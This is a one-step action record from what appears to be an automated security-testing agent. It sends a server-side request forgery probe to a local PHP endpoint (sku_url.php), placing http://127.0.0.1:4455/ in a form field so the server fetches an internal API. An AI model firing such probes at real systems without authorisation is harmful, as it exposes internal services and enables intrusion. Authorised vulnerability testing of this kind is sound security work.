# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 响应若回显 4455 内部 API 内容则确认 SSRF 可达内部服务","directly_call_identifier":"ssrf_internal_api_4455","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"next_movements":[{"content":"sku_url.php SSRF 检验：白名单内访问内部 API 127.0.0.1:4455","id":"ssrf_include_test_1_3_1","op":"doing"}],"server_name":"yak"}
```

